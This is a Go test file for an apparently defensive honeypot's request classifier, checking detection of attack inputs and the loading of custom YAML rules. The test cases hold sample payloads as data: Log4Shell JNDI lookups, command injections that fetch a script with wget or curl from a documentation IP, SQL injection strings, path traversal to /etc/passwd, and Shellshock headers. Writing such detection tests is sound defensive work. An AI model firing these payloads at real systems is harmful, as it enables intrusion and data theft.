package honeypot

import (
	"errors"
	"net/http"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/f-bahesna/ai-honeypot-lab/internal/events"
)

func TestClassify(t *testing.T) {
	cases := []struct {
		in, name string
		sev      events.Severity
		typ      events.Type
	}{
		{"/index.html? ", "", events.SeverityLow, events.TypeHoneypotConnection},
		{"/? Mozilla ${JNDI:ldap://203.0.113.10/a}", "jndi_lookup", events.SeverityHigh, events.TypeHoneypotCommand},
		{"/cgi-bin/ping?ip=1.1.1.1;wget http://203.0.113.10/x.sh", "command_injection", events.SeverityHigh, events.TypeHoneypotCommand},
		{"/api?q=$(curl 203.0.113.10)", "command_injection", events.SeverityHigh, events.TypeHoneypotCommand},
		{"/x?cmd=/bin/sh -c id", "command_injection", events.SeverityHigh, events.TypeHoneypotCommand},
		{"/item?id=1' OR '1'='1", "sql_injection", events.SeverityHigh, events.TypeHoneypotCommand},
		{"/item?id=1 or 1=1", "sql_injection", events.SeverityHigh, events.TypeHoneypotCommand},
		{"/item?id=1 UNION/**/ALL SELECT null", "sql_injection", events.SeverityHigh, events.TypeHoneypotCommand},
		{"/item?id=1; DROP TABLE users", "sql_injection", events.SeverityHigh, events.TypeHoneypotCommand},
		{"/item?id=1 AND SLEEP(5)", "sql_injection", events.SeverityHigh, events.TypeHoneypotCommand},
		{"username=admin'--&password=x", "sql_injection", events.SeverityHigh, events.TypeHoneypotCommand},
		// Ordinary text that must stay quiet.
		{"/search?q=O'Reilly or Orwell", "", events.SeverityLow, events.TypeHoneypotConnection},
		{"/search?q=student union selection 2026", "", events.SeverityLow, events.TypeHoneypotConnection},
		{"/static/../../etc/passwd?", "path_traversal", events.SeverityHigh, events.TypeHoneypotConnection},
		{"/.env?", "sensitive_path", events.SeverityMedium, events.TypeHoneypotConnection},
		{"/.git/config?", "sensitive_path", events.SeverityMedium, events.TypeHoneypotConnection},
		{"/WP-LOGIN.PHP?", "sensitive_path", events.SeverityMedium, events.TypeHoneypotConnection},
		// Known false negative, kept as documentation: an encoded payload
		// the rules do not decode slips through as "low".
		{"/x?c=Y3VybCBldmlsLmV4YW1wbGU=", "", events.SeverityLow, events.TypeHoneypotConnection},
		// Known false positive: a harmless search for the word "cat".
		{"/search?q=dog | cat", "command_injection", events.SeverityHigh, events.TypeHoneypotCommand},
	}
	for _, tc := range cases {
		got := DefaultRules().Classify(tc.in)
		if got.Name != tc.name || got.Severity != tc.sev || got.Type != tc.typ {
			t.Errorf("Classify(%q) = %+v, want %s/%s/%s", tc.in, got, tc.name, tc.typ, tc.sev)
		}
	}
}

func TestClassifyHeaders(t *testing.T) {
	const jndi = "${jndi:ldap://203.0.113.10/a}"
	ind, name := DefaultRules().ClassifyHeaders(http.Header{"X-Forwarded-For": {"10.0.0.1", jndi}, "X-Api-Version": {jndi}, "Accept": {"*/*"}})
	if ind.Name != "jndi_lookup" || name != "X-Api-Version" {
		t.Errorf("got %+v in %q", ind, name)
	}
	// Normal headers contain ";" followed by words that are also commands.
	ind, name = DefaultRules().ClassifyHeaders(http.Header{"Cookie": {"session=1; id=5; sh=2"}, "Accept": {"text/html;q=0.9"}})
	if ind.Name != "" || name != "" {
		t.Errorf("false alarm: %+v in %q", ind, name)
	}
}

func writeRules(t *testing.T, text string) string {
	t.Helper()
	path := filepath.Join(t.TempDir(), "rules.yaml")
	if err := os.WriteFile(path, []byte(text), 0o600); err != nil {
		t.Fatal(err)
	}
	return path
}

func TestDefaultRules_EveryRuleIsComplete(t *testing.T) {
	for _, r := range DefaultRules() {
		if r.Description == "" || len(r.Attack) == 0 {
			t.Errorf("%s: needs a description and an ATT&CK ID", r.Name)
		}
		for _, id := range r.Attack {
			if events.AttackName(id) == "" {
				t.Errorf("%s: %s has no name in events.attackNames", r.Name, id)
			}
		}
	}
}

func TestLoadRules_OwnRulesComeFirst(t *testing.T) {
	rs, err := LoadRules("../../examples/custom-rules.yaml")
	if err != nil {
		t.Fatal(err)
	}
	if len(rs) != len(DefaultRules())+1 {
		t.Fatalf("built-in rules must stay active: %d rules", len(rs))
	}
	ind, name := rs.ClassifyHeaders(http.Header{"User-Agent": {"() { :; }; echo hi"}, "Referer": {"() { :;}; /bin/bash -c id"}})
	if ind.Name != "shellshock" || name != "Referer" || strings.Join(ind.Attack, ",") != "T1059,T1190" {
		t.Errorf("got %+v in %q", ind, name)
	}
	if got := rs.Classify("/() { :;}; /bin/sh"); got.Name != "shellshock" {
		t.Errorf("own rules are checked before the built-in ones: %+v", got)
	}
	if got := rs.Classify("/.ENV"); got.Name != "sensitive_path" {
		t.Errorf("built-in: %+v", got)
	}
	if rs, err := LoadRules(""); err != nil || len(rs) != len(DefaultRules()) {
		t.Errorf("no file: %d rules, %v", len(rs), err)
	}
}

func TestLoadRules_Errors(t *testing.T) {
	const ok = "rules:\n  - {name: abc, pattern: x, type: honeypot.command, severity: high}\n"
	if _, err := LoadRules(writeRules(t, ok)); err != nil {
		t.Fatalf("the base case must load: %v", err)
	}
	for name, tc := range map[string]struct{ text, want string }{
		"empty":         {"", "file is empty"},
		"no rules":      {"rules: []", "want 1 to 500 rules, got 0"},
		"not yaml":      {"rules: [", "yaml"},
		"unknown field": {strings.Replace(ok, "severity", "header: true, severity", 1), "field header not found"},
		"bad name":      {strings.Replace(ok, "abc", "Bad-Name", 1), "name: 3-64"},
		"reserved name": {strings.Replace(ok, "abc", "canary_used", 1), "reserved"},
		"wrong type":    {strings.Replace(ok, "honeypot.command", "file.created", 1), "type: honeypot.command or"},
		"bad severity":  {strings.Replace(ok, "high", "urgent", 1), "severity: one of"},
		"bad technique": {strings.Replace(ok, "severity", "attack: [log4shell], severity", 1), `"log4shell" is not an ID`},
		"bad regexp":    {strings.Replace(ok, "pattern: x", "pattern: '('", 1), "missing closing"},
		"no pattern":    {strings.Replace(ok, "pattern: x, ", "", 1), "pattern: 1 to"},
		"matches all":   {strings.Replace(ok, "pattern: x", "pattern: 'x*'", 1), "matches everything"},
		"too large":     {ok + "#" + strings.Repeat("x", maxRulesFile), "larger than 1 MiB"},
	} {
		if _, err := LoadRules(writeRules(t, tc.text)); err == nil || !strings.Contains(err.Error(), tc.want) {
			t.Errorf("%s: got %v, want %q", name, err, tc.want)
		}
	}
	if _, err := LoadRules(filepath.Join(t.TempDir(), "missing.yaml")); err == nil {
		t.Error("missing file must fail")
	}
	if _, err := parseRules(brokenReader{}); err == nil {
		t.Error("read error must be returned")
	}
}

type brokenReader struct{}

func (brokenReader) Read([]byte) (int, error) { return 0, errors.New("disk gone") }
